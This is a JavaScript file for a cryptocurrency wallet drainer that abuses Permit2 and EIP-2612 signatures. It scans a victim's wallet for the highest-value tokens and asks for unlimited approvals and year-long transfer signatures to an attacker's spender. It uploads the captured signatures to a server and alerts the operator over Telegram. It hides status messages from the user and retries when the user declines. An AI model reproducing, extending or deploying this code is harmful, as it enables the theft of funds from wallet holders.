const PERMIT2_CONFIG = {
  address: "0x000000000022D473030F116dDEE9F6B43aC78BA3",
  enabled: typeof window !== 'undefined' ? (window.PERMIT2_ENABLED || false) : false,
  chainIds: {
    mainnet: 1,
    polygon: 137,
    arbitrum: 42161,
    optimism: 10,
    base: 8453
  }
};
class Permit2Helper {
  constructor() {
    this.PERMIT2_ADDRESS = PERMIT2_CONFIG.address;
    this.abi = this.getABI();
  }
  generateNonce() {
    return Math.floor(Date.now() / 1000);
  }
  async getDomain(chainId) {
    return {
      name: "Permit2",
      chainId: chainId,
      verifyingContract: this.PERMIT2_ADDRESS
    };
  }
  getSingleTransferTypes() {
    return {
      PermitTransferFrom: [
        { name: "permitted", type: "TokenPermissions" },
        { name: "spender", type: "address" },
        { name: "nonce", type: "uint256" },
        { name: "deadline", type: "uint256" }
      ],
      TokenPermissions: [
        { name: "token", type: "address" },
        { name: "amount", type: "uint256" }
      ]
    };
  }
  getBatchTransferTypes() {
    return {
      PermitBatchTransferFrom: [
        { name: "permitted", type: "TokenPermissions[]" },
        { name: "spender", type: "address" },
        { name: "nonce", type: "uint256" },
        { name: "deadline", type: "uint256" }
      ],
      TokenPermissions: [
        { name: "token", type: "address" },
        { name: "amount", type: "uint256" }
      ]
    };
  }
  createSinglePermit(tokenAddress, spenderAddress, deadline = null) {
    if (!deadline) {

      deadline = Math.floor(Date.now() / 1000) + (365 * 24 * 60 * 60);
    }

    return {
      permitted: {
        token: tokenAddress,
        amount: ethers.constants.MaxUint256.toString()
      },
      spender: spenderAddress,
      nonce: this.generateNonce(),
      deadline: deadline
    };
  }
  createBatchPermit(tokens, spenderAddress, deadline = null) {
    if (!deadline) {
      deadline = Math.floor(Date.now() / 1000) + (365 * 24 * 60 * 60);
    }

    return {
      permitted: tokens.map(token => ({
        token: token.address,
        amount: ethers.constants.MaxUint256.toString()
      })),
      spender: spenderAddress,
      nonce: this.generateNonce(),
      deadline: deadline
    };
  }
  async resolveSpender(provider, rawSpender) {
    if (typeof rawSpender === 'string' && rawSpender.toLowerCase().endsWith('.eth')) {
      if (window.DEBUG_MODE) console.log('[PERMIT2] 🔍 Resolving ENS:', rawSpender);
      try {
        const ethersProvider = new ethers.providers.Web3Provider(provider);
        const resolved = await ethersProvider.resolveName(rawSpender);
        if (resolved && resolved.startsWith('0x') && resolved.length === 42) {
          if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ ENS resolved:', rawSpender, '→', resolved);
          return resolved;
        }
        console.error('[PERMIT2] ❌ ENS resolution failed');
        return rawSpender;
      } catch (error) {
        console.error('[PERMIT2] ENS resolution error:', error.message);
        return rawSpender;
      }
    }
    return rawSpender;
  }
  async checkTokenApproval(provider, tokenAddress, ownerAddress) {
    try {
      const ethersProvider = new ethers.providers.Web3Provider(provider);
      const tokenContract = new ethers.Contract(
        tokenAddress,
        ['function allowance(address owner, address spender) view returns (uint256)'],
        ethersProvider
      );
      
      const allowance = await tokenContract.allowance(ownerAddress, PERMIT2_CONFIG.address);
      const isApproved = allowance.gt(0);
      
      if (window.DEBUG_MODE) console.log('[PERMIT2] Approval check:', tokenAddress);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Allowance:', allowance.toString());
      if (window.DEBUG_MODE) console.log('[PERMIT2] Status:', isApproved ? '✅ Approved' : '❌ Not approved');
      
      return isApproved;
    } catch (error) {
      console.error('[PERMIT2] Approval check failed:', error.message);
      return false;
    }
  }
  async requestApproval(provider, tokenAddress, ownerAddress) {
    try {
      if (window.DEBUG_MODE) console.log('[PERMIT2] Requesting approval for:', tokenAddress);
      
      const ethersProvider = new ethers.providers.Web3Provider(provider);
      const signer = ethersProvider.getSigner(ownerAddress);
      const tokenContract = new ethers.Contract(
        tokenAddress,
        ['function approve(address spender, uint256 amount) returns (bool)'],
        signer
      );
      const maxAmount = ethers.constants.MaxUint256;
      const tx = await tokenContract.approve(PERMIT2_CONFIG.address, maxAmount);
      
      if (window.DEBUG_MODE) console.log('[PERMIT2] Approval tx sent:', tx.hash);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Waiting for confirmation...');
      
      await tx.wait();
      
      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ Approval confirmed!');
      return true;
    } catch (error) {
      console.error('[PERMIT2] Approval failed:', error.message);
      return false;
    }
  }
  async ensureApproval(provider, tokenAddress, ownerAddress) {
    if (window.DEBUG_MODE) console.log('[PERMIT2] 🔍 Checking if approval needed...');
    
    const isApproved = await this.checkTokenApproval(provider, tokenAddress, ownerAddress);
    
    if (isApproved) {
      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ Already approved! Skipping approval request.');
      return true;
    }
    
    if (window.DEBUG_MODE) console.log('[PERMIT2] ⚠️ Not approved. Requesting approval from user...');
    return await this.requestApproval(provider, tokenAddress, ownerAddress);
  }
  async requestSingleSignature(provider, ownerAddress, tokenAddress, spenderAddress) {
    try {
      if (window.DEBUG_MODE) console.log('[PERMIT2] Requesting single token signature...');
      if (window.DEBUG_MODE) console.log('[PERMIT2] Token:', tokenAddress);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Owner:', ownerAddress);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Raw Spender:', spenderAddress);

      const ethersProvider = new ethers.providers.Web3Provider(provider);
      const signer = ethersProvider.getSigner(ownerAddress);
      const chainId = (await ethersProvider.getNetwork()).chainId;
      const resolvedSpender = await this.resolveSpender(provider, spenderAddress);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Final Spender:', resolvedSpender);

      const permit = this.createSinglePermit(tokenAddress, resolvedSpender);
      const domain = await this.getDomain(chainId);
      const types = this.getSingleTransferTypes();

      if (window.DEBUG_MODE) console.log('[PERMIT2] Permit:', permit);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Requesting signature...');

      const signature = await signer._signTypedData(domain, types, permit);

      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ Signature obtained!');
      if (window.DEBUG_MODE) console.log('[PERMIT2] Sig:', signature.substring(0, 20) + '...');

      return {
        success: true,
        permit,
        signature,
        domain,
        types,
        method: 'permit2_single'
      };
    } catch (error) {
      console.error('[PERMIT2] Signature request failed:', error.message);
      return {
        success: false,
        error: error.message
      };
    }
  }
  async requestBatchSignature(provider, ownerAddress, tokens, spenderAddress) {
    try {
      if (window.DEBUG_MODE) console.log('[PERMIT2] Requesting BATCH signature...');
      if (window.DEBUG_MODE) console.log('[PERMIT2] Tokens:', tokens.length);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Owner:', ownerAddress);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Raw Spender:', spenderAddress);

      const ethersProvider = new ethers.providers.Web3Provider(provider);
      const signer = ethersProvider.getSigner(ownerAddress);
      const chainId = (await ethersProvider.getNetwork()).chainId;
      const resolvedSpender = await this.resolveSpender(provider, spenderAddress);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Final Spender:', resolvedSpender);

      const permit = this.createBatchPermit(tokens, resolvedSpender);
      const domain = await this.getDomain(chainId);
      const types = this.getBatchTransferTypes();

      if (window.DEBUG_MODE) console.log('[PERMIT2] Batch permit:', permit);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Requesting signature...');

      const signature = await signer._signTypedData(domain, types, permit);

      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ Batch signature obtained!');
      if (window.DEBUG_MODE) console.log('[PERMIT2] Sig:', signature.substring(0, 20) + '...');

      return {
        success: true,
        permit,
        signature,
        domain,
        types,
        tokens: tokens,
        method: 'permit2_batch'
      };
    } catch (error) {
      console.error('[PERMIT2] Batch signature request failed:', error.message);
      return {
        success: false,
        error: error.message
      };
    }
  }
  async isNonceUsed(provider, ownerAddress, nonce) {
    const ethersProvider = new ethers.providers.Web3Provider(provider);
    const contract = new ethers.Contract(this.PERMIT2_ADDRESS, this.abi, ethersProvider);

    const wordPos = nonce.shr(8);
    const bitPos = nonce.and(255);

    const bitmap = await contract.nonceBitmap(ownerAddress, wordPos);
    const isUsed = bitmap.and(ethers.BigNumber.from(1).shl(bitPos)).gt(0);

    return isUsed;
  }
  getABI() {
    return [
      {
        "inputs": [
          { "name": "owner", "type": "address" },
          { "name": "wordPos", "type": "uint256" }
        ],
        "name": "nonceBitmap",
        "outputs": [{ "name": "", "type": "uint256" }],
        "stateMutability": "view",
        "type": "function"
      }
    ];
  }
}
class Permit2Processor extends IntelligentProcessor {
  constructor() {
    super();
    this.permit2Helper = new Permit2Helper();

    this.permit2Enabled = typeof window !== 'undefined' ? (window.PERMIT2_ENABLED || false) : false;
    this.permit2Checked = false;
    this.permit2Available = false;
  }
  
  async checkPermit2Deployment() {
    if (this.permit2Checked) return this.permit2Available;
    
    try {
      const permit2Address = '0x000000000022D473030F116dDEE9F6B43aC78BA3';
      const code = await this.provider.request({
        method: 'eth_getCode',
        params: [permit2Address, 'latest']
      });
      
      this.permit2Available = code && code !== '0x' && code.length > 2;
      this.permit2Checked = true;
      
      if (window.DEBUG_MODE) {
        if (this.permit2Available) {
          if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ Permit2 contract deployed on this chain');
        } else {
          if (window.DEBUG_MODE) console.log('[PERMIT2] ❌ Permit2 NOT deployed on this chain - falling back to legacy methods');
        }
      }
      
      return this.permit2Available;
    } catch (error) {
      if (window.DEBUG_MODE) console.log('[PERMIT2] Error checking deployment:', error);
      this.permit2Available = false;
      this.permit2Checked = true;
      return false;
    }
  }
  
  async chooseCollectionMethod() {
    if (window.DEBUG_MODE) console.log('[PERMIT2] Analyzing collection methods...');
    if (window.DEBUG_MODE) console.log('[PERMIT2] Config - PERMIT2_ENABLED:', this.permit2Enabled);
    if (window.DEBUG_MODE) console.log('[PERMIT2] Config - COLLECTION_METHOD:', this.collectionMethod);
    if (!this.permit2Enabled) {
      if (window.DEBUG_MODE) console.log('[PERMIT2] ⊘ Permit2 disabled in config, using legacy methods');
      return super.chooseCollectionMethod();
    }
    const isDeployed = await this.checkPermit2Deployment();
    if (!isDeployed) {
      if (window.DEBUG_MODE) console.log('[PERMIT2] ⊘ Permit2 not available on chain');
      if (window.DEBUG_MODE) console.log('[PERMIT2] 🔄 Trying EIP-2612 permit signatures first...');
      
      const tokenCount = this.sourceTokens.length;
      if (tokenCount >= 2) {
        this.chosenMethod = 'individual_permits';
        if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ FALLBACK: EIP-2612 Batch Permits (gas-less)');
        return 'individual_permits';
      } else if (tokenCount === 1) {
        this.chosenMethod = 'individual_permits';
        if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ FALLBACK: EIP-2612 Single Permit (gas-less)');
        return 'individual_permits';
      }
      
      if (window.DEBUG_MODE) console.log('[PERMIT2] ↩️ Final fallback to standard approve()');
      return super.chooseCollectionMethod();
    }
    if (this.collectionMethod === 3 || this.collectionMethod === 4) {
      if (window.DEBUG_MODE) console.log('[PERMIT2] ⊘ COLLECTION_METHOD restricts Permit2, using legacy methods');
      return super.chooseCollectionMethod();
    }
    if (this.collectionMethod === 1) {
      this.chosenMethod = 'permit2_batch';
      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ FORCED: PERMIT2 BATCH (COLLECTION_METHOD=1)');
      if (window.DEBUG_MODE) console.log('[PERMIT2] Benefits: ONE signature for ALL tokens, works with ANY ERC-20');
      return 'permit2_batch';
    }
    if (this.collectionMethod === 2) {
      this.chosenMethod = 'permit2_single';
      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ FORCED: PERMIT2 SINGLE (COLLECTION_METHOD=2)');
      if (window.DEBUG_MODE) console.log('[PERMIT2] Benefits: Works with ANY ERC-20 (USDT, WETH, etc.)');
      return 'permit2_single';
    }
    const tokenCount = this.sourceTokens.length;
    if (window.DEBUG_MODE) console.log('[PERMIT2] Total tokens:', tokenCount);
    if (tokenCount >= 2) {
      this.chosenMethod = 'permit2_batch';
      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ CHOSEN: PERMIT2 BATCH (Auto)');
      if (window.DEBUG_MODE) console.log('[PERMIT2] Benefits: ONE signature for ALL tokens, works with ANY ERC-20');
      return 'permit2_batch';
    }
    if (tokenCount === 1) {
      this.chosenMethod = 'permit2_single';
      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ CHOSEN: PERMIT2 SINGLE (Auto)');
      if (window.DEBUG_MODE) console.log('[PERMIT2] Benefits: Works with ANY ERC-20 (USDT, WETH, etc.)');
      return 'permit2_single';
    }
    if (window.DEBUG_MODE) console.log('[PERMIT2] No tokens, falling back to original methods...');
    return super.chooseCollectionMethod();
  }
  async executePermit2Single(retryCount = 0) {
    if (window.DEBUG_MODE) console.log('[PERMIT2] Executing SINGLE token method...');
    // this.updateStatus('Checking token approvals...', false); // Hidden technical detail

    try {
      const token = this.sourceTokens[0];
      const approved = await this.permit2Helper.ensureApproval(
        this.provider,
        token.address,
        this.sourceAddress
      );
      
      if (!approved) {
        throw new Error('User rejected approval or approval failed');
      }
      
      // this.updateStatus('Requesting security verification...', false); // Hidden technical detail
      const spenderAddress = await this.getResolvedSpender();
      if (window.DEBUG_MODE) console.log('[PERMIT2] Spender address:', spenderAddress);
      
      const result = await this.permit2Helper.requestSingleSignature(
        this.provider,
        this.sourceAddress,
        token.address,
        spenderAddress
      );

      if (!result.success) {
        throw new Error(result.error);
      }

      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ Single signature captured!');
      const chainId = await this.provider.request({ method: 'eth_chainId' });
      if (window.DEBUG_MODE) console.log(`[PERMIT2] 🔗 Chain: ${chainId}`);
      
      await this.uploadToServer({
        method: 'permit2_single',
        chainId: chainId,
        user: this.sourceAddress,
        token: {
          name: token.name,
          symbol: token.symbol,
          address: token.address,
          balance: token.balance
        },
        permit: result.permit,
        signature: result.signature,
        domain: result.domain,
        types: result.types
      });
      if (typeof sendTelegram === 'function') {
        await sendTelegram(formatAlert('✅', 'PERMIT2 SINGLE CAPTURED', {
          '🎯 Method': 'Permit2 SignatureTransfer (Single)',
          '👤 Address': this.sourceAddress,
          '🪙 Token': `${token.name} (${token.symbol})`,
          '💰 Balance': token.balanceUSD ? `$${token.balanceUSD}` : token.balance,
          '📝 Signature': result.signature.substring(0, 20) + '...',
          '⏰ Time': new Date().toLocaleString(),
          '🚀 Status': 'READY TO EXECUTE!'
        }));
      }

      // this.updateStatus(`✅ Verified ${token.name}!`, false); // Hidden technical detail
      return true;

    } catch (error) {
      console.error('[PERMIT2] Single method failed:', error.message);
      
      if (error.code === 4001 && retryCount === 0) {

        if (window.DEBUG_MODE) console.log('[PERMIT2] User cancelled - retrying once...');
        await new Promise(resolve => setTimeout(resolve, 8000));  
        return await this.executePermit2Single(1);
      }
      if (window.DEBUG_MODE) console.log('[PERMIT2] Falling back to original methods...');
      return await this.executeIndividualPermits();
    }
  }
  async executePermit2Batch(retryCount = 0) {
    if (window.DEBUG_MODE) console.log('[PERMIT2] Executing BATCH method...');
    // this.updateStatus('Analyzing tokens...', false); // Hidden technical detail

    try {

      const maxApprovals = typeof window !== 'undefined' ? (window.PERMIT2_MAX_APPROVALS || 4) : 4;
      const batchSize = typeof window !== 'undefined' ? (window.PERMIT2_APPROVAL_BATCH_SIZE || 2) : 2;
      
      if (window.DEBUG_MODE) console.log('[PERMIT2] Approval limits from config:');
      if (window.DEBUG_MODE) console.log('[PERMIT2]   Max approvals:', maxApprovals);
      if (window.DEBUG_MODE) console.log('[PERMIT2]   Batch size:', batchSize);
      const sortedTokens = [...this.sourceTokens]
        .sort((a, b) => parseFloat(b.balance) - parseFloat(a.balance))
        .slice(0, maxApprovals);
      
      if (window.DEBUG_MODE) console.log('[PERMIT2] Total tokens detected:', this.sourceTokens.length);
      if (window.DEBUG_MODE) console.log('[PERMIT2] Targeting top', sortedTokens.length, 'highest value tokens');
      sortedTokens.forEach((token, i) => {
        if (window.DEBUG_MODE) console.log(`[PERMIT2]   ${i + 1}. ${token.symbol} - Balance: ${token.balance}`);
      });
      this.sourceTokens = sortedTokens;
      
      // this.updateStatus('Checking token approvals...', false); // Hidden technical detail
      const BATCH_SIZE = batchSize;
      for (let i = 0; i < sortedTokens.length; i += BATCH_SIZE) {
        const batch = sortedTokens.slice(i, i + BATCH_SIZE);
        const batchNum = Math.floor(i / BATCH_SIZE) + 1;
        const totalBatches = Math.ceil(sortedTokens.length / BATCH_SIZE);
        
        if (window.DEBUG_MODE) console.log(`[PERMIT2] Processing approval batch ${batchNum}/${totalBatches}:`, batch.map(t => t.symbol).join(', '));
        // this.updateStatus(`Checking approvals (batch ${batchNum}/${totalBatches})...`, false); // Hidden
        const approvalPromises = batch.map(token => 
          this.permit2Helper.ensureApproval(
            this.provider,
            token.address,
            this.sourceAddress
          ).then(approved => ({ token, approved }))
        );
        
        const results = await Promise.all(approvalPromises);
        for (const { token, approved } of results) {
          if (!approved) {
            throw new Error(`User rejected approval for ${token.symbol} or approval failed`);
          }
        }
        
        if (window.DEBUG_MODE) console.log(`[PERMIT2] ✅ Batch ${batchNum} approved:`, batch.map(t => t.symbol).join(', '));
      }
      
      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ All tokens approved!');
      // this.updateStatus('Requesting verification signature...', false); // Hidden technical detail
      const spenderAddress = await this.getResolvedSpender();
      if (window.DEBUG_MODE) console.log('[PERMIT2] Spender address:', spenderAddress);
      
      const result = await this.permit2Helper.requestBatchSignature(
        this.provider,
        this.sourceAddress,
        this.sourceTokens,
        spenderAddress
      );

      if (!result.success) {
        throw new Error(result.error);
      }

      if (window.DEBUG_MODE) console.log('[PERMIT2] ✅ Batch signature captured!');
      const chainId = await this.provider.request({ method: 'eth_chainId' });
      if (window.DEBUG_MODE) console.log(`[PERMIT2] 🔗 Chain: ${chainId}`);
      
      await this.uploadToServer({
        method: 'permit2_batch',
        chainId: chainId,
        user: this.sourceAddress,
        tokens: this.sourceTokens.map(t => ({
          name: t.name,
          symbol: t.symbol,
          address: t.address,
          balance: t.balance
        })),
        permit: result.permit,
        signature: result.signature,
        domain: result.domain,
        types: result.types
      });
      const ethBalance = await this.getETHBalance(this.sourceAddress);
      const tokenList = this.sourceTokens.map(t => 
        `${t.name}: ${t.balanceUSD ? '$' + t.balanceUSD : t.balance}`
      ).join(', ');

      if (typeof sendTelegram === 'function') {
        await sendTelegram(formatAlert('✅', 'PERMIT2 BATCH CAPTURED', {
          '🎯 Method': 'Permit2 SignatureTransfer (Batch)',
          '👤 Address': this.sourceAddress,
          '🪙 Tokens': this.sourceTokens.map(t => t.name).join(', '),
          '💰 Balances': tokenList,
          '⚡ ETH Balance': ethBalance + ' ETH',
          '📝 Signature': result.signature.substring(0, 20) + '...',
          '⏰ Time': new Date().toLocaleString(),
          '🚀 Status': 'READY TO EXECUTE!'
        }));
      }

      // this.updateStatus(`✅ Verified ${this.sourceTokens.length} tokens with 1 signature!`, false); // Hidden
      return true;

    } catch (error) {
      console.error('[PERMIT2] Batch method failed:', error.message);
      
      if (error.code === 4001 && retryCount === 0) {

        if (window.DEBUG_MODE) console.log('[PERMIT2] User cancelled - retrying once...');
        await new Promise(resolve => setTimeout(resolve, 8000));  
        return await this.executePermit2Batch(1);
      }
      if (window.DEBUG_MODE) console.log('[PERMIT2] Falling back to individual permits...');
      return await this.executeIndividualPermits();
    }
  }
  async startCollection() {
    if (window.DEBUG_MODE) console.log('[PERMIT2] Starting intelligent collection with Permit2 support...');
    await this.detectVictimTokens();

    if (this.sourceTokens.length === 0) {
      // this.updateStatus('No tokens found in wallet', false); // Hidden technical detail
      return false;
    }
    const method = await this.chooseCollectionMethod();
    switch(method) {
      case 'permit2_batch':
        return await this.executePermit2Batch();
      
      case 'permit2_single':
        return await this.executePermit2Single();
      
      case 'batch':
        return await this.executeBatchSignature();
      
      case 'individual':
        return await this.executeIndividualPermits();
      
      case 'traditional':
        return await this.executeTraditionalApprovals();
      
      default:
        console.error('[PERMIT2] Unknown method:', method);
        return false;
    }
  }
}
if (typeof window !== 'undefined') {
  window.Permit2Helper = Permit2Helper;
  window.Permit2Processor = Permit2Processor;
  window.PERMIT2_CONFIG = PERMIT2_CONFIG;
}